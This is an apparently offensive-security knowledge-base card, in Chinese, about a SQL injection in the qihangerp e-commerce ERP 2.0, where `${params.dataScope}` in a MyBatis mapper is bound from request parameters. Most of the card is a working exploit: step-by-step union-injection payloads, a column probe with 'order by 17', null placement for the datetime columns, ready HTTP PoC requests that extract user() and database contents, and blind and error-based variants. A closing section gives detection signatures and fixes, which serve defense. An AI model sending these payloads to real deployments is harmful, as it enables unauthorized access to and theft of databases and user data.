---
id: web-generic-sqli-qihangerp-datascope-params-union-injection
title: 启航电商ERP 2.0 的 ${params.dataScope} SQL 注入：order by 探列 + 17 列 union 回显
type: scenario
domain: web
path: web/generic/sqli
technique: qihangerp-datascope-params-union-sqli
tags:
- sqli
- java
- mybatis
- datascope
- union
- code-audit
- spring
- qihangerp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1050
  verified_at: '2026-12-10T18:58:47+08:00'
  notes: 已对照原文全文与图01-23逐张核对：SysUserMapper selectUserList 末尾${params.dataScope}拼接、params[dataScope]绑定Map、order by 17探列(图18)、union数字列500(图19-20)、第12列login_date/第14列create_time置null后200回显(图22)、user()替换第3列回显root@localhost(图23)均与原文一致；affected_versions原文2.0仅为审计目标版本非受影响声明已clear并同步staging；dedup与RuoYi dataScope卡仅related非同链；未复跑
url: /docs/web/generic/sqli/web-generic-sqli-qihangerp-datascope-params-union-injection/
draft: false
kb_aliases:
- 启航电商ERP SQL注入
- qihangerp 代审
- params[dataScope]
- SysUserMapper selectUserList
- 数据范围拼接注入
- order by 17 列 union
---

## 一句话结论

启航电商ERP 2.0 的 `SysUserMapper.xml` 在 `selectUserList` 末尾用 `${params.dataScope}` 文本拼接数据范围条件，而 `params` 是可由请求参数 `params[dataScope]` 直接绑定的 Map；持有有效 JWT 的调用者向 `/api/sys-api/system/user/list` 传入 `params[dataScope]=and 1=2 union select ...` 即可做 union 注入——`order by 17` 探得 17 列，因 `u.login_date`/`u.create_time` 为 datetime，union 中对应位置须填 `null` 才能正常回显，最终可读出 `user()` 等任意数据库数据（原文回显 `root@localhost`）。

## 原理

- `SysUser`（及其他查询实体）继承带 `private Map<String, Object> params` 的基类，Spring MVC 会把请求中的 `params[dataScope]=...` 绑定进该 Map，攻击者完全控制其值。
- `SysUserMapper.xml` 的 `selectUserList` 在 WHERE 子句末尾直接写 `${params.dataScope}`：`${}` 是 SQL 解析前的纯文本替换（不是 `#{}` 预编译），值中的空格、注释符、`union` 等都会成为 SQL 语法的一部分。
- 原文审计路径：确认 MyBatis 依赖 → 全局搜索 `${` 命中 `SysUserMapper.xml` 等多处 `params.dataScope` → 沿 Mapper→Service→Controller 追到 `GET /api/sys-api/system/user/list`，接口需要有效 token（JWT 过滤器做认证）。
- 利用细节：`and 1=2 order by 17 -- ` 返回正常即列数为 17；`union select 1,...,17` 若在 datetime 列位置填数字会因类型不匹配返回 500（原文借报错确认了执行 SQL），把 `u.login_date`（第 12 列）与 `u.create_time`（第 14 列）位置替换为 `null` 后回显 union 行；再把某列替换为 `user()` 等函数即可带出数据库信息（原文 userName 字段回显 `root@localhost`）。
- 为什么成立：数据范围过滤本应由服务端切面生成结构化条件，但 `${params.dataScope}` 把客户端可绑定的 Map 值当 SQL 片段拼接，任何能访问该列表接口并让 dataScope 未被切面覆盖的账号都能注入；原文以登录后的有效 token 演示注入成功，但所用账号角色与切面是否清空/覆盖请求值原文未说明，复现时需按实际权限配置确认。

## 触发条件

- 目标为启航电商ERP 2.0（qihangerp）或同源 RuoYi 衍生代码的同类部署，Mapper 使用 `${params.dataScope}` 且未做切面清空/白名单。
- 攻击者能获得任意有效登录 token（普通账号、默认/弱口令后台账号等）访问 `/api/sys-api/system/user/list` 等使用 `@DataScope` 的列表接口。
- 数据库错误信息可回显（便于探列与确认 SQL），或可改用布尔/时间盲注。

## 利用步骤

1. 登录系统获取 JWT；请求 `GET /api/sys-api/system/user/list` 确认接口可达与参数绑定（`params[dataScope]`）。
2. 探列：`params[dataScope]=and 1=2 order by 17 -- `，页面正常返回说明 17 列；递增/递减确认边界。
3. 联合查询：`params[dataScope]=and 1=2 union select 1,2,3,4,5,6,7,8,9,10,11,13,14,15,16,17 -- `（datetime 列先填数字）观察 500 报错与执行 SQL，确认列含义。
4. 把 `u.login_date`（第 12 列）与 `u.create_time`（第 14 列）位置改为 `null`：
   `params[dataScope]=and 1=2 union select 1,2,3,4,5,6,7,8,9,10,11,null,13,null,15,16,17 -- `，得到 200 与 union 回显行。
5. 将任意回显列替换为 `user()`/`database()`/子查询，读取库名、表名与敏感数据。
6. 同法适用于其他 `${params.dataScope}` 的列表/导出接口；记录证据后按授权范围停止。

## PoC

```http
GET /api/sys-api/system/user/list?params%5bdataScope%5d=and+1=2+order+by+17+--+ HTTP/1.1
Host: target
Authorization: Bearer <token>
```

```http
GET /api/sys-api/system/user/list?params%5bdataScope%5d=and+1=2+union+select+1,2,user(),4,5,6,7,8,9,10,11,null,13,null,15,16,17+--+ HTTP/1.1
Host: target
Authorization: Bearer <token>
```

```text
# 原文响应（节选）：HTTP/1.1 200 OK
{"total":1,"rows":[{"userId":1,"deptId":2,"userName":"root@localhost",...}],"code":200,"msg":"查询成功"}
```

说明：原文实测 order by 17 正常、直接 union 数字列报 500（datetime 类型不匹配），第 12/14 列置 null 后回显 union 行，并以 `user()` 回显 `root@localhost`；本库未复跑。

## 变体与关联

- 变体：其他继承 BaseEntity 的实体与 `@DataScope` 列表/导出接口（角色、部门、分配用户列表）同样含 `${params.dataScope}`，注入点可平移。
- 变体：无回显时改 `extractvalue`/`updatexml` 报错注入或 `sleep`/`benchmark` 时间盲注；列数不足时可 `concat` 多值。
- 关联：[[web-generic-sqli-ruoyi-datascope-params-admin-bypass]]（同 sink 的 RuoYi <=4.6.1 admin 跳过切面场景；本卡为启航 ERP 2.0 部署，原文以登录会话直接注入）、[[web-generic-sqli-mybatis-dollar-brace-injection]]（`${}` 文本替换的通用原理与五类落点）、[[code-analysis-source-audit-java-web-request-chain-injection-trace]]（Controller→Service→Mapper 污点追踪方法）。
- 边界：切面在入口清空 `dataScope`（clearDataScope 修复）、Mapper 改为白名单结构化条件、或接口要求额外权限且无法获得账号时，注入不可达。

## 检测与防御

- 检测：请求参数 `params[dataScope]` 的值含 `order by`、`union`、`extractvalue`、`sleep` 等特征；列表接口响应 500 且错误含 SQL 语法/类型信息；MyBatis 日志中出现拼接后的异常 SQL。
- 修复：在数据权限切面入口清空请求绑定的 `dataScope` 后由服务端重建；Mapper 中禁止 `${params.dataScope}`，改为服务端生成的白名单条件。
- 加固：默认/弱口令必须修改并加登录限制；列表与导出接口做权限与参数审计；数据库账号最小权限、关闭详细错误回显。
